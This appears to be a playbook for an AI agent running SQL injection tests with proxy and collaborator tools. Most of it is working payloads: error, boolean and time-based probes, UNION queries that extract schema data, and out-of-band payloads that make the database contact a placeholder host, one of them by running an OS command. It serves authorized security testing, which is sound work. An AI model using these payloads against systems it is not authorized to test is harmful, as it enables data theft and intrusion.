# SQL Injection Testing

Test for SQL injection vulnerabilities across all injection contexts.

## Detection Phases

### Phase 1: Identify Injection Points
Use `get_proxy_http_history_regex`:
```
id=|user=|search=|query=|filter=|sort=|order=
page=|limit=|offset=|category=|product=|item=
```

### Phase 2: Error-Based Detection
Send via `send_http1_request` with break characters:

| Payload | Purpose |
|---------|---------|
| `'` | Break string literal |
| `"` | Break double-quoted string |
| `\` | Escape next char |
| `')` | Close parenthesized |
| `'))` | Close nested |
| `';` | Terminate statement |
| `'--` | Comment rest |
| `'#` | MySQL comment |
| `';--` | Terminate + comment |

If response contains database errors (ORA-, PostgreSQL, MySQL, SQLite, MSSQL), you've found injection.

### Phase 3: Boolean-Based Blind
Send pairs and compare:

| Payload A (True) | Payload B (False) |
|------------------|-------------------|
| `' AND 1=1--` | `' AND 1=2--` |
| `' AND 'a'='a` | `' AND 'a'='b` |
| `) AND 1=1--` | `) AND 1=2--` |
| `' OR 1=1--` | `' OR 1=2--` |
| `' AND 2>1--` | `' AND 2<1--` |

Boolean blind confirmed when true/false responses differ consistently.

### Phase 4: Time-Based Blind
When no error or boolean difference visible:

| Payload | DB |
|---------|-----|
| `'; WAITFOR DELAY '0:0:5'--` | MSSQL |
| `' AND SLEEP(5)--` | MySQL |
| `' AND pg_sleep(5)--` | PostgreSQL |
| `' AND RANDOMBLOB(50000000)--` | SQLite |
| `'; DBMS_LOCK.SLEEP(5)--` | Oracle |

Time-blind confirmed when response takes 5+ seconds longer than baseline.

### Phase 5: UNION-Based
Determine column count first:
- `' ORDER BY 1--`, `' ORDER BY 2--`, ... until error

Then test UNION:
- `' UNION SELECT NULL--`
- `' UNION SELECT NULL,NULL--`
- `' UNION SELECT NULL,NULL,NULL--`

Once column count found, extract data:
- `' UNION SELECT @@version,NULL,NULL--` (DB version)
- `' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--`

### Phase 6: Out-of-Band (Professional)
Use `generate_collaborator_payload`, then inject:

| Payload | DB |
|---------|-----|
| `'; EXEC xp_dirtree '//COLLAB/a'--` | MSSQL |
| `' AND LOAD_FILE('\\\\COLLAB\\a')--` | MySQL |
| `' OR copy (SELECT '') to program 'nslookup COLLAB'--` | PostgreSQL |

Then `get_collaborator_interactions` to confirm.

## Database Fingerprinting

| Error Pattern | DB |
|---------------|-----|
| `ORA-` | Oracle |
| `PostgreSQL` / `pg_` | PostgreSQL |
| `MySQL` / `SQL syntax` / `mariadb` | MySQL/MariaDB |
| `Microsoft SQL` / `MSSQL` / `ODBC` | MSSQL |
| `SQLite` / `sqlite` | SQLite |

## Common Injection Contexts
- **WHERE clauses**: `SELECT * FROM users WHERE id = {input}`
- **ORDER BY**: `SELECT * FROM users ORDER BY {input}`
- **LIMIT/OFFSET**: `SELECT * FROM users LIMIT {input}`
- **INSERT**: `INSERT INTO users VALUES ('{input}')`
- **UPDATE**: `UPDATE users SET name='{input}' WHERE id=1`
